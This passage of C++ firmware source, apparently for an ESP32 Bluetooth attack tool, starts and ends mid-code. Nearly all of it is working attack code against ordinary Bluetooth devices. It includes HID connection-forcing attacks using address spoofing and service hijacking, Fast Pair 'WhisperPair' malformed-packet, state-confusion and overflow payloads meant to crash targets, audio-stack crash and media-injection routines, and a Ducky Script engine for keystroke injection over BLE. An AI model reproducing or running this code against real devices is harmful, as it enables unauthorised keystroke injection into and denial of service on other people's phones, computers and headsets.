        if (bleSuiteDelayEsc(300)) return false;
        if (!BLEStateManager::initBLE(String(spoofedAddr.c_str()), ESP_PWR_LVL_P9)) return false;

        NimBLEClient *pClient = NimBLEDevice::createClient();
        if (pClient) {
            BLEStateManager::registerClient(pClient);
            pClient->setConnectTimeout(5 * 1000);
            bool connected = pClient->connect(target, false);
            if (connected) {
                showAttackProgress("Address spoofing worked!", TFT_GREEN);
                pClient->disconnect();
                BLEStateManager::unregisterClient(pClient);
                NimBLEDevice::deleteClient(pClient);
                cleanup.disable();
                return true;
            }
            BLEStateManager::unregisterClient(pClient);
            NimBLEDevice::deleteClient(pClient);
        }
    }
    return false;
}

bool HIDExploitEngine::tryServiceDiscoveryHijack(NimBLEAddress target, HIDDeviceProfile profile) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    showAttackProgress("Service discovery hijack...", TFT_CYAN);

    BLEStateManager::deinitBLE();
    delay(300);
    BLEStateManager::initBLE("ServiceHijack");
    NimBLEDevice::setPower(ESP_PWR_LVL_P9);

    NimBLEClient *pClient = NimBLEDevice::createClient();
    if (!pClient) return false;

    BLEStateManager::registerClient(pClient);

    pClient->setConnectTimeout(8 * 1000);
    bool connected = pClient->connect(target, false);

    if (connected) {
        delay(50);
        NimBLERemoteService *pHIDService = pClient->getService(NimBLEUUID((uint16_t)0x1812));
        if (pHIDService) {
            uint8_t fakeDescriptor[] = {0x05, 0x01, 0x09, 0x06, 0xA1, 0x01, 0x05, 0x07};
            const std::vector<NimBLERemoteCharacteristic *> &chars = pHIDService->getCharacteristics(true);
            for (auto &ch : chars) {
                if (ch->canWrite()) {
                    ch->writeValue(fakeDescriptor, sizeof(fakeDescriptor), true);
                    break;
                }
            }
        }

        showAttackProgress("Service hijack attempted!", TFT_GREEN);
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        cleanup.disable();
        return true;
    }

    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);
    return false;
}

HIDConnectionResult
HIDExploitEngine::forceHIDConnection(NimBLEAddress target, const String &deviceName, int rssi) {
    HIDConnectionResult result;
    result.success = false;
    result.client = nullptr;
    result.attemptTime = 0;
    result.attemptCount = 0;

    HIDDeviceProfile profile = analyzeHIDDevice(target, deviceName, rssi);

    std::vector<std::pair<String, bool (HIDExploitEngine::*)(NimBLEAddress, HIDDeviceProfile)>> attacks;

    if (profile.isAppleDevice) {
        attacks.push_back({"AppleSpoof", &HIDExploitEngine::tryAppleMagicSpoof});
        attacks.push_back({"SecurityBypass", &HIDExploitEngine::trySecurityModeBypass});
        attacks.push_back({"ConnectionParam", &HIDExploitEngine::tryConnectionParameterAttack});
    } else if (profile.isWindowsDevice) {
        attacks.push_back({"WindowsBypass", &HIDExploitEngine::tryWindowsHIDBypass});
        attacks.push_back({"BootProtocol", &HIDExploitEngine::tryBootProtocolInjection});
        attacks.push_back({"StateConfusion", &HIDExploitEngine::tryRapidStateConfusion});
    } else if (profile.isAndroidDevice) {
        attacks.push_back({"AndroidJustWorks", &HIDExploitEngine::tryAndroidJustWorks});
        attacks.push_back({"Preconnection", &HIDExploitEngine::tryHIDReportPreconnection});
        attacks.push_back({"AddressSpoof", &HIDExploitEngine::tryAddressSpoofingAttack});
    } else {
        attacks.push_back({"BootProtocol", &HIDExploitEngine::tryBootProtocolInjection});
        attacks.push_back({"AndroidJustWorks", &HIDExploitEngine::tryAndroidJustWorks});
        attacks.push_back({"WindowsBypass", &HIDExploitEngine::tryWindowsHIDBypass});
        attacks.push_back({"AppleSpoof", &HIDExploitEngine::tryAppleMagicSpoof});
        attacks.push_back({"StateConfusion", &HIDExploitEngine::tryRapidStateConfusion});
        attacks.push_back({"ConnectionParam", &HIDExploitEngine::tryConnectionParameterAttack});
        attacks.push_back({"SecurityBypass", &HIDExploitEngine::trySecurityModeBypass});
        attacks.push_back({"ServiceHijack", &HIDExploitEngine::tryServiceDiscoveryHijack});
    }

    result.attemptCount = attacks.size();

    for (size_t i = 0; i < attacks.size(); i++) {
        showAttackProgress(String("Trying " + attacks[i].first + "...").c_str(), TFT_YELLOW);
        if ((this->*attacks[i].second)(target, profile)) {
            result.success = true;
            result.method = attacks[i].first;
            result.attemptTime = millis();
            showAttackProgress(String("Success with " + attacks[i].first).c_str(), TFT_GREEN);
            break;
        }
        delay(300);
    }
    return result;
}

bool HIDExploitEngine::executeHIDInjection(NimBLEAddress target, const String &duckyScript) {
    HIDDuckyService duckyService;
    return duckyService.forceInjectDuckyScript(target, duckyScript, "", 0);
}

bool HIDExploitEngine::testHIDVulnerability(NimBLEAddress target) {
    String connectionMethod = "";
    NimBLEClient *pClient = attemptConnectionWithStrategies(target, connectionMethod);
    if (!pClient) return false;

    bool hasHID = false, hasWriteAccess = false;
    const std::vector<NimBLERemoteService *> &services = pClient->getServices(true);
    for (auto &service : services) {
        std::string uuidStr = service->getUUID().toString();
        if (uuidStr.find("1812") != std::string::npos) {
            hasHID = true;
            const std::vector<NimBLERemoteCharacteristic *> &chars = service->getCharacteristics(true);
            for (auto &ch : chars) {
                if (ch->canWrite()) {
                    hasWriteAccess = true;
                    break;
                }
            }
        }
    }

    pClient->disconnect();
    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);
    BLEStateManager::deinitBLE(true);
    return hasHID && hasWriteAccess;
}

//=============================================================================
// WhisperPair Exploit (FastPair Crypto Attacks)
//=============================================================================

WhisperPairExploit::WhisperPairExploit() : bleManager() {}

NimBLERemoteCharacteristic *WhisperPairExploit::findKBPCharacteristic(NimBLERemoteService *fastpairService) {
    if (!fastpairService) return nullptr;
    const char *kbpUuids[] = {
        "a92ee202-5501-4e6b-90fb-79a8c1f2e5a8", "fe2c1234-8366-4814-8eb0-01de32100bea", nullptr
    };
    for (int i = 0; kbpUuids[i] != nullptr; i++) {
        NimBLERemoteCharacteristic *ch = fastpairService->getCharacteristic(NimBLEUUID(kbpUuids[i]));
        if (ch && ch->canWrite()) return ch;
    }
    const std::vector<NimBLERemoteCharacteristic *> &chars = fastpairService->getCharacteristics(true);
    for (auto &ch : chars) {
        if (ch->canWrite()) return ch;
    }
    return nullptr;
}

bool WhisperPairExploit::performRealHandshake(NimBLERemoteCharacteristic *kbpChar, uint8_t *devicePubKey) {
    if (!kbpChar) return false;
    uint8_t public_key[65];
    size_t pub_len = 65;
    if (!crypto.generateValidKeyPair(public_key, &pub_len)) return false;

    uint8_t seeker_hello[67] = {0};
    seeker_hello[0] = 0x00;
    seeker_hello[1] = 0x00;
    memcpy(&seeker_hello[2], public_key, 65);

    bool success = kbpChar->writeValue(seeker_hello, 67, true);
    if (!success) return false;

    delay(200);
    try {
        std::string response = kbpChar->readValue();
        if (response.length() >= 67) {
            const uint8_t *respData = (const uint8_t *)response.data();
            if (respData[0] == 0x00 && respData[1] == 0x00) {
                memcpy(devicePubKey, &respData[2], 65);
                return true;
            }
        }
    } catch (...) { return false; }
    return false;
}

bool WhisperPairExploit::sendProtocolAttack(
    NimBLERemoteCharacteristic *kbpChar, const uint8_t *devicePubKey
) {
    if (!kbpChar) return false;

    uint8_t private_key[32], ephemeral_pub[65];
    if (!crypto.generateEphemeralKeyPair(ephemeral_pub, private_key)) return false;

    uint8_t shared_secret[32];
    if (!crypto.ecdhComputeSharedSecret(private_key, devicePubKey, shared_secret)) {
        crypto.generatePlausibleSharedSecret(devicePubKey, shared_secret);
    }

    uint8_t nonce[16];
    crypto.generateValidNonce(nonce);

    uint8_t exploit_packet[256];
    exploit_packet[0] = 0x02;
    exploit_packet[1] = 0x00;
    memcpy(&exploit_packet[2], nonce, 16);

    uint8_t fake_encrypted[200];
    memset(fake_encrypted, 0x41, sizeof(fake_encrypted));
    fake_encrypted[0] = 0x80;
    fake_encrypted[1] = 0x00;
    fake_encrypted[2] = 0x00;
    fake_encrypted[3] = 0x00;

    memcpy(&exploit_packet[18], fake_encrypted, 200);
    exploit_packet[218] = 0x00;
    exploit_packet[219] = 0x00;
    exploit_packet[220] = 0x00;
    exploit_packet[221] = 0x00;

    for (int i = 0; i < 8; i++) exploit_packet[222 + i] = esp_random() & 0xFF;

    bool sent = kbpChar->writeValue(exploit_packet, 230, true);
    if (sent) delay(400);
    return sent;
}

bool WhisperPairExploit::sendStateConfusionAttack(NimBLERemoteCharacteristic *kbpChar) {
    if (!kbpChar) return false;

    uint8_t attack_packets[][120] = {
        {0x01, 0x00},
        {0x03,
         0x00, 0x00,
         0x00, 0x00,
         0x00, 0x00,
         0x00, 0x00,
         0x00, 0x00,
         0x00, 0x00,
         0x00, 0x00,
         0x00, 0x00,
         0x00},
        {0x02, 0xFF},
        {0x00, 0x01},
        {0xFF, 0x00}
    };

    bool anySent = false;
    for (int i = 0; i < 5; i++) {
        bool sent = kbpChar->writeValue(attack_packets[i], i == 0 ? 2 : (i == 1 ? 18 : 120), true);
        if (sent) anySent = true;
        delay(150);
    }
    return anySent;
}

bool WhisperPairExploit::sendCryptoOverflowAttack(NimBLERemoteCharacteristic *kbpChar) {
    if (!kbpChar) return false;

    uint8_t malformed_key[65];
    malformed_key[0] = 0x04;
    for (int i = 1; i < 65; i++) malformed_key[i] = (i % 2 == 0) ? 0xFF : 0x00;

    uint8_t overflow_packet[512];
    overflow_packet[0] = 0x00;
    overflow_packet[1] = 0x00;
    memcpy(&overflow_packet[2], malformed_key, 65);

    for (int i = 67; i < 512; i++) {
        overflow_packet[i] = esp_random() & 0xFF;
        if (i > 400) overflow_packet[i] = 0x00;
    }

    bool sent1 = kbpChar->writeValue(overflow_packet, 512, true);
    delay(300);

    uint8_t account_key_overflow[300];
    account_key_overflow[0] = 0x03;
    account_key_overflow[1] = 0x00;
    memset(&account_key_overflow[2], 0x41, 298);

    bool sent2 = kbpChar->writeValue(account_key_overflow, 300, true);
    return (sent1 || sent2);
}

bool WhisperPairExploit::testForVulnerability(NimBLERemoteCharacteristic *kbpChar) {
    if (!kbpChar) return false;
    // Only a lost characteristic signal counts: a read that throws (device
    // dropped the link or the attribute vanished). An empty read simply means
    // the characteristic is write-only and proves nothing.
    if (!kbpChar->canRead()) return false;
    try {
        kbpChar->readValue();
    } catch (...) { return true; }
    return false;
}

bool WhisperPairExploit::execute(NimBLEAddress target) {
    if (!confirmAttack(target.toString().c_str())) return false;

    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    String connectionMethod = "";
    NimBLEClient *pClient = attemptConnectionWithStrategies(target, connectionMethod);
    if (!pClient) {
        showAttackResult(false, "Failed to connect");
        return false;
    }

    BLEStateManager::registerClient(pClient);
    showAttackProgress("Connected! Testing vulnerability...", TFT_GREEN);
    delay(500);

    NimBLERemoteService *pService = pClient->getService(NimBLEUUID((uint16_t)0xFE2C));
    if (!pService) {
        showAttackResult(false, "FastPair service not found");
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        return false;
    }

    NimBLERemoteCharacteristic *pKbpChar = findKBPCharacteristic(pService);
    if (!pKbpChar) {
        showAttackResult(false, "No writable KBP characteristic");
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        return false;
    }

    delay(500);
    uint8_t devicePubKey[65];
    bool handshakeOk = performRealHandshake(pKbpChar, devicePubKey);

    bool exploitSuccess = false;
    if (handshakeOk) {
        showAttackProgress("Handshake OK! Sending protocol attack...", TFT_YELLOW);
        exploitSuccess = sendProtocolAttack(pKbpChar, devicePubKey);
        delay(400);
    } else {
        showAttackProgress("Handshake failed, trying state confusion...", TFT_ORANGE);
        exploitSuccess = sendStateConfusionAttack(pKbpChar);
        delay(400);
    }

    bool isVulnerable = testForVulnerability(pKbpChar);

    if (!exploitSuccess || !isVulnerable) {
        showAttackProgress("Trying crypto overflow attack...", TFT_RED);
        sendCryptoOverflowAttack(pKbpChar);
        delay(500);
        isVulnerable = testForVulnerability(pKbpChar) || isVulnerable;
    }

    bool stillConnected = pClient->isConnected();
    pClient->disconnect();
    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);
    delay(300);
    cleanup.disable();

    // Success means the payload was actually written. A crash (target stopped
    // responding) is reported as a possible impact, never assumed.
    bool payloadDelivered = exploitSuccess || isVulnerable;
    if (payloadDelivered) {
        std::vector<String> lines = {
            "WHISPERPAIR EXPLOIT",
            "Connection: " + connectionMethod,
            "Handshake: " + String(handshakeOk ? "OK" : "FAILED"),
            "Payload: ACCEPTED",
            "Target: " + String(isVulnerable || !stillConnected ? "STOPPED RESPONDING" : "STILL ALIVE"),
            "",
            "Crash is possible, not proven"
        };
        showDeviceInfoScreen(
            isVulnerable || !stillConnected ? "PAYLOAD + DROP" : "PAYLOAD DELIVERED", lines,
            isVulnerable || !stillConnected ? TFT_ORANGE : TFT_GREEN, TFT_BLACK
        );
        return true;
    } else {
        std::vector<String> lines = {
            "WHISPERPAIR EXPLOIT",
            "Connection: " + connectionMethod,
            "Result: payload rejected",
            "",
            "Device validated or ignored",
            "the write requests"
        };
        showDeviceInfoScreen("EXPLOIT FAILED", lines, TFT_RED, TFT_WHITE);
        return false;
    }
}

bool WhisperPairExploit::executeSilent(NimBLEAddress target) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    bleManager.prepareForConnection();
    NimBLEClient *pClient = nullptr;
    if (!bleManager.connectToDevice(target, &pClient, true)) {
        bleManager.cleanupAfterAttack();
        return false;
    }

    BLEStateManager::registerClient(pClient);

    NimBLERemoteService *pService = pClient->getService(NimBLEUUID((uint16_t)0xFE2C));
    if (!pService) {
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        bleManager.cleanupAfterAttack();
        return false;
    }

    NimBLERemoteCharacteristic *pKbpChar = findKBPCharacteristic(pService);
    if (!pKbpChar) {
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        bleManager.cleanupAfterAttack();
        return false;
    }

    uint8_t devicePubKey[65];
    bool handshakeOk = performRealHandshake(pKbpChar, devicePubKey);
    bool protocolAttack = sendProtocolAttack(pKbpChar, devicePubKey);
    bool stateAttack = sendStateConfusionAttack(pKbpChar);
    bool cryptoAttack = sendCryptoOverflowAttack(pKbpChar);
    bool crashed = testForVulnerability(pKbpChar);

    pClient->disconnect();
    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);
    bleManager.cleanupAfterAttack();
    cleanup.disable();

    return (handshakeOk && protocolAttack && crashed) || (stateAttack && crashed) ||
           (cryptoAttack && crashed);
}

bool WhisperPairExploit::executeAdvanced(NimBLEAddress target, int attackType) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    bleManager.prepareForConnection();
    NimBLEClient *pClient = nullptr;
    if (!bleManager.connectToDevice(target, &pClient, true)) {
        bleManager.cleanupAfterAttack();
        return false;
    }

    BLEStateManager::registerClient(pClient);

    NimBLERemoteService *pService = pClient->getService(NimBLEUUID((uint16_t)0xFE2C));
    if (!pService) {
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        bleManager.cleanupAfterAttack();
        return false;
    }

    NimBLERemoteCharacteristic *pKbpChar = findKBPCharacteristic(pService);
    if (!pKbpChar) {
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        bleManager.cleanupAfterAttack();
        return false;
    }

    bool success = false;
    uint8_t devicePubKey[65];

    switch (attackType) {
        case 0:
            if (performRealHandshake(pKbpChar, devicePubKey))
                success = sendProtocolAttack(pKbpChar, devicePubKey);
            break;
        case 1: success = sendStateConfusionAttack(pKbpChar); break;
        case 2: success = sendCryptoOverflowAttack(pKbpChar); break;
        case 3: success = performRealHandshake(pKbpChar, devicePubKey); break;
    }

    bool crashed = testForVulnerability(pKbpChar);

    pClient->disconnect();
    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);
    bleManager.cleanupAfterAttack();
    cleanup.disable();

    return success && crashed;
}

//=============================================================================
// Audio Attack Service
//=============================================================================

bool AudioAttackService::findAndAttackAudioServices(NimBLEClient *pClient) {
    if (!pClient || !pClient->isConnected()) return false;
    bool anyAttackSuccess = false;

    const std::vector<NimBLERemoteService *> &services = pClient->getServices(true);
    for (auto &service : services) {
        NimBLEUUID uuid = service->getUUID();
        std::string uuidStr = uuid.toString();

        if (uuidStr.find("110e") != std::string::npos || uuidStr.find("110f") != std::string::npos) {
            if (attackAVRCP(service)) anyAttackSuccess = true;
        } else if (uuidStr.find("1843") != std::string::npos || uuidStr.find("b4b4") != std::string::npos) {
            if (attackAudioMedia(service)) anyAttackSuccess = true;
        } else if (uuidStr.find("1124") != std::string::npos || uuidStr.find("1125") != std::string::npos) {
            if (attackTelephony(service)) anyAttackSuccess = true;
        } else if (uuidStr.find("1844") != std::string::npos) {
            if (attackAudioMedia(service)) anyAttackSuccess = true;
        }
    }
    return anyAttackSuccess;
}

bool AudioAttackService::attackAVRCP(NimBLERemoteService *avrcpService) {
    if (!avrcpService) return false;
    NimBLERemoteCharacteristic *pChar = nullptr;
    const char *avrcpUuids[] = {
        "b4b40101-b4b4-4a8f-9deb-bc87b8e0a8f5",
        "0000110e-0000-1000-8000-00805f9b34fb",
        "0000110f-0000-1000-8000-00805f9b34fb",
        nullptr
    };

    for (int i = 0; avrcpUuids[i] != nullptr; i++) {
        pChar = avrcpService->getCharacteristic(NimBLEUUID(avrcpUuids[i]));
        if (pChar && pChar->canWrite()) break;
    }

    if (!pChar) {
        const std::vector<NimBLERemoteCharacteristic *> &chars = avrcpService->getCharacteristics(true);
        for (auto &ch : chars) {
            if (ch->canWrite()) {
                pChar = ch;
                break;
            }
        }
    }
    if (!pChar) return false;

    uint8_t playCmd[] = {0x00, 0x48, 0x00, 0x00, 0x00};
    uint8_t volUpCmd[] = {0x00, 0x44, 0x00, 0x00, 0x00};
    uint8_t oversizedPacket[256];
    memset(oversizedPacket, 0x41, sizeof(oversizedPacket));
    oversizedPacket[0] = 0xFF;
    oversizedPacket[1] = 0xFF;
    uint8_t invalidState[] = {0x00, 0xFF, 0xFF, 0xFF, 0xFF};

    bool playSent = pChar->writeValue(playCmd, sizeof(playCmd), true);
    delay(200);
    bool volSent = pChar->writeValue(volUpCmd, sizeof(volUpCmd), true);
    delay(200);
    bool crashSent = pChar->writeValue(oversizedPacket, sizeof(oversizedPacket), true);
    delay(300);
    bool stateSent = pChar->writeValue(invalidState, sizeof(invalidState), true);

    return (playSent || volSent || crashSent || stateSent);
}

bool AudioAttackService::attackAudioMedia(NimBLERemoteService *mediaService) {
    if (!mediaService) return false;
    NimBLERemoteCharacteristic *pMediaChar = nullptr;
    const char *mediaUuids[] = {
        "b4b40201-b4b4-4a8f-9deb-bc87b8e0a8f5",
        "00002b01-0000-1000-8000-00805f9b34fb",
        "00002b02-0000-1000-8000-00805f9b34fb",
        nullptr
    };

    for (int i = 0; mediaUuids[i] != nullptr; i++) {
        pMediaChar = mediaService->getCharacteristic(NimBLEUUID(mediaUuids[i]));
        if (pMediaChar && pMediaChar->canWrite()) break;
    }

    if (!pMediaChar) {
        const std::vector<NimBLERemoteCharacteristic *> &chars = mediaService->getCharacteristics(true);
        for (auto &ch : chars) {
            if (ch->canWrite()) {
                pMediaChar = ch;
                break;
            }
        }
    }
    if (!pMediaChar) return false;

    uint8_t commands[][5] = {
        {0x01, 0x00, 0x00, 0x00, 0x00},
        {0x02, 0x00, 0x00, 0x00, 0x00},
        {0x03, 0x00, 0x00, 0x00, 0x00},
        {0x04, 0x00, 0x00, 0x00, 0x00},
        {0x05, 0x00, 0x00, 0x00, 0x00},
        {0x06, 0x00, 0x00, 0x00, 0x00},
        {0xFF, 0xFF, 0xFF, 0xFF, 0xFF}
    };

    bool anySent = false;
    for (int i = 0; i < 7; i++) {
        bool sent = pMediaChar->writeValue(commands[i], 5, true);
        if (sent) anySent = true;
        delay(150);
    }
    return anySent;
}

bool AudioAttackService::attackTelephony(NimBLERemoteService *teleService) {
    if (!teleService) return false;
    NimBLERemoteCharacteristic *pAlertChar = nullptr;
    const char *alertUuids[] = {
        "00002a43-0000-1000-8000-00805f9b34fb",
        "00002a44-0000-1000-8000-00805f9b34fb",
        "00002a45-0000-1000-8000-00805f9b34fb",
        nullptr
    };

    for (int i = 0; alertUuids[i] != nullptr; i++) {
        pAlertChar = teleService->getCharacteristic(NimBLEUUID(alertUuids[i]));
        if (pAlertChar && pAlertChar->canWrite()) break;
    }
    if (!pAlertChar) return false;

    uint8_t alertHigh[] = {0x02}, alertMild[] = {0x01}, invalidAlert[] = {0xFF};
    bool alert1 = pAlertChar->writeValue(alertHigh, 1, true);
    delay(300);
    bool alert2 = pAlertChar->writeValue(alertMild, 1, true);
    delay(300);
    bool alert3 = pAlertChar->writeValue(invalidAlert, 1, true);

    return (alert1 || alert2 || alert3);
}

bool AudioAttackService::executeAudioAttack(NimBLEAddress target) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    String connectionMethod = "";
    NimBLEClient *pClient = attemptConnectionWithStrategies(target, connectionMethod);
    if (!pClient) return false;

    BLEStateManager::registerClient(pClient);
    bool success = findAndAttackAudioServices(pClient);

    pClient->disconnect();
    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);
    cleanup.disable();
    delay(300);
    return success;
}

bool AudioAttackService::injectMediaCommands(NimBLEAddress target) { return executeAudioAttack(target); }

bool AudioAttackService::crashAudioStack(NimBLEAddress target) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    String connectionMethod = "";
    NimBLEClient *pClient = attemptConnectionWithStrategies(target, connectionMethod);
    if (!pClient) return false;

    BLEStateManager::registerClient(pClient);

    NimBLERemoteService *pService = pClient->getService(NimBLEUUID((uint16_t)0x110E));
    if (!pService) pService = pClient->getService(NimBLEUUID((uint16_t)0x110F));
    if (!pService) {
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        return false;
    }

    NimBLERemoteCharacteristic *pChar = nullptr;
    const std::vector<NimBLERemoteCharacteristic *> &chars = pService->getCharacteristics(true);
    for (auto &ch : chars) {
        if (ch->canWrite()) {
            pChar = ch;
            break;
        }
    }
    if (!pChar) {
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        return false;
    }

    uint8_t crashPacket1[128], crashPacket2[64], crashPacket3[256];
    memset(crashPacket1, 0xFF, sizeof(crashPacket1));
    memset(crashPacket2, 0x00, sizeof(crashPacket2));
    memset(crashPacket3, 0x41, sizeof(crashPacket3));

    bool sent1 = pChar->writeValue(crashPacket1, sizeof(crashPacket1), true);
    delay(200);
    bool sent2 = pChar->writeValue(crashPacket2, sizeof(crashPacket2), true);
    delay(200);
    bool sent3 = pChar->writeValue(crashPacket3, sizeof(crashPacket3), true);

    pClient->disconnect();
    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);
    cleanup.disable();
    delay(300);
    return (sent1 || sent2 || sent3);
}

//=============================================================================
// Ducky Script Engine
//=============================================================================

DuckyScriptEngine::DuckyScriptEngine() : scriptLoaded(false) {}

DuckyScriptEngine::HIDKeycode DuckyScriptEngine::charToKeycode(char c) {
    if (c >= 'a' && c <= 'z') return {0, (uint8_t)(0x04 + (c - 'a'))};
    if (c >= 'A' && c <= 'Z') return {0x02, (uint8_t)(0x04 + (c - 'A'))};
    if (c >= '0' && c <= '9') {
        if (c == '0') return {0, 0x27};
        return {0, (uint8_t)(0x1E + (c - '1'))};
    }

    switch (c) {
        case ' ': return {0, 0x2C};
        case '\n': return {0, 0x28};
        case '\t': return {0, 0x2B};
        case '!': return {0x02, 0x1E};
        case '@': return {0x02, 0x1F};
        case '#': return {0x02, 0x20};
        case '$': return {0x02, 0x21};
        case '%': return {0x02, 0x22};
        case '^': return {0x02, 0x23};
        case '&': return {0x02, 0x24};
        case '*': return {0x02, 0x25};
        case '(': return {0x02, 0x26};
        case ')': return {0x02, 0x27};
        case '-': return {0, 0x2D};
        case '_': return {0x02, 0x2D};
        case '=': return {0, 0x2E};
        case '+': return {0x02, 0x2E};
        case '[': return {0, 0x2F};
        case '{': return {0x02, 0x2F};
        case ']': return {0, 0x30};
        case '}': return {0x02, 0x30};
        case '\\': return {0, 0x31};
        case '|': return {0x02, 0x31};
        case ';': return {0, 0x33};
        case ':': return {0x02, 0x33};
        case '\'': return {0, 0x34};
        case '"': return {0x02, 0x34};
        case '`': return {0, 0x35};
        case '~': return {0x02, 0x35};
        case ',': return {0, 0x36};
        case '<': return {0x02, 0x36};
        case '.': return {0, 0x37};
        case '>': return {0x02, 0x37};
        case '/': return {0, 0x38};
        case '?': return {0x02, 0x38};
        default: return {0, 0x2C};
    }
}

bool DuckyScriptEngine::parseLine(String line) {
    line.trim();
    if (line.length() == 0 || line.startsWith("//") || line.startsWith("REM")) return true;

    DuckyCommand cmd;
    if (line.startsWith("DELAY ")) {
        cmd.command = "DELAY";
        cmd.parameter = line.substring(6);
        cmd.delay_ms = cmd.parameter.toInt();
        commands.push_back(cmd);
        return true;
    }
    if (line.startsWith("STRING ")) {
        cmd.command = "STRING";
        cmd.parameter = line.substring(7);
        cmd.delay_ms = 0;
        commands.push_back(cmd);
        return true;
    }
    if (line.startsWith("DEFAULT_DELAY ")) {
        cmd.command = "DEFAULT_DELAY";
        cmd.parameter = line.substring(14);
        cmd.delay_ms = cmd.parameter.toInt();
        commands.push_back(cmd);
        return true;
    }
    if (line.startsWith("GUI ")) {
        cmd.command = "GUI";
        cmd.parameter = line.substring(4).charAt(0);
        cmd.delay_ms = 0;
        commands.push_back(cmd);
        return true;
    }
    if (line.startsWith("CTRL-") || line.startsWith("ALT-") || line.startsWith("SHIFT-")) {
        cmd.command = "COMBO";
        cmd.parameter = line;
        cmd.delay_ms = 0;
        commands.push_back(cmd);
        return true;
    }

    if (line == "ENTER") cmd.command = "SPECIAL";
    else if (line == "SPACE") cmd.command = "SPECIAL";
    else if (line == "TAB") cmd.command = "SPECIAL";
    else if (line == "UP") cmd.command = "SPECIAL";
    else if (line == "DOWN") cmd.command = "SPECIAL";
    else if (line == "LEFT") cmd.command = "SPECIAL";
    else if (line == "RIGHT") cmd.command = "SPECIAL";
    else if (line == "DELETE") cmd.command = "SPECIAL";
    else if (line == "HOME") cmd.command = "SPECIAL";
    else if (line == "END") cmd.command = "SPECIAL";
    else if (line == "INSERT") cmd.command = "SPECIAL";
    else if (line == "PAGEUP") cmd.command = "SPECIAL";
    else if (line == "PAGEDOWN") cmd.command = "SPECIAL";
    else if (line == "ESC") cmd.command = "SPECIAL";
    else if (line == "F1") cmd.command = "SPECIAL";
    else if (line == "F2") cmd.command = "SPECIAL";
    else if (line == "F3") cmd.command = "SPECIAL";
    else if (line == "F4") cmd.command = "SPECIAL";
    else if (line == "F5") cmd.command = "SPECIAL";
    else if (line == "F6") cmd.command = "SPECIAL";
    else if (line == "F7") cmd.command = "SPECIAL";
    else if (line == "F8") cmd.command = "SPECIAL";
    else if (line == "F9") cmd.command = "SPECIAL";
    else if (line == "F10") cmd.command = "SPECIAL";
    else if (line == "F11") cmd.command = "SPECIAL";
    else if (line == "F12") cmd.command = "SPECIAL";

    if (cmd.command.length() > 0) {
        cmd.parameter = line;
        commands.push_back(cmd);
        return true;
    }

    cmd.command = "STRING";
    cmd.parameter = line;
    cmd.delay_ms = 0;
    commands.push_back(cmd);
    return true;
}

bool DuckyScriptEngine::loadFromSD(const String &filename) {
    commands.clear();
    if (!setupSdCard()) return false;
    File file = SD.open(filename);
    if (!file) return false;

    while (file.available()) {
        String line = file.readStringUntil('\n');
        if (!parseLine(line)) {
            file.close();
            return false;
        }
    }
    file.close();
    scriptLoaded = true;
    return true;
}

bool DuckyScriptEngine::loadFromString(const String &script) {
    commands.clear();
    int start = 0, end = script.indexOf('\n');
    while (end != -1) {
        String line = script.substring(start, end);
        if (!parseLine(line)) return false;
        start = end + 1;
        end = script.indexOf('\n', start);
    }
    String line = script.substring(start);
    if (line.length() > 0)
        if (!parseLine(line)) return false;
    scriptLoaded = true;
    return true;
}

std::vector<DuckyCommand> DuckyScriptEngine::getCommands() { return commands; }
bool DuckyScriptEngine::isLoaded() { return scriptLoaded; }
void DuckyScriptEngine::clear() {
    commands.clear();
    scriptLoaded = false;
}
size_t DuckyScriptEngine::getCommandCount() { return commands.size(); }

//=============================================================================
// HID Ducky Service
//=============================================================================

HIDDuckyService::HIDDuckyService() : defaultDelay(100) {}

bool HIDDuckyService::sendHIDReport(NimBLERemoteCharacteristic *pChar, uint8_t modifier, uint8_t keycode) {
    if (!pChar) return false;
    uint8_t report[8] = {0};
    report[0] = modifier;
    report[2] = keycode;

    bool sent = pChar->writeValue(report, 8, true);
    delay(10);

    uint8_t nullReport[8] = {0};
    pChar->writeValue(nullReport, 8, true);
    delay(10);
    return sent;
}

bool HIDDuckyService::sendString(NimBLERemoteCharacteristic *pChar, const String &str) {
    for (size_t i = 0; i < str.length(); i++) {
        DuckyScriptEngine::HIDKeycode kc = duckyEngine.charToKeycode(str.charAt(i));
        if (!sendHIDReport(pChar, kc.modifier, kc.keycode)) return false;
        delay(30);
    }
    return true;
}

bool HIDDuckyService::sendSpecialKey(NimBLERemoteCharacteristic *pChar, const String &key) {
    uint8_t modifier = 0, keycode = 0;

    if (key == "ENTER") keycode = 0x28;
    else if (key == "ESC") keycode = 0x29;
    else if (key == "BACKSPACE") keycode = 0x2A;
    else if (key == "TAB") keycode = 0x2B;
    else if (key == "SPACE") keycode = 0x2C;
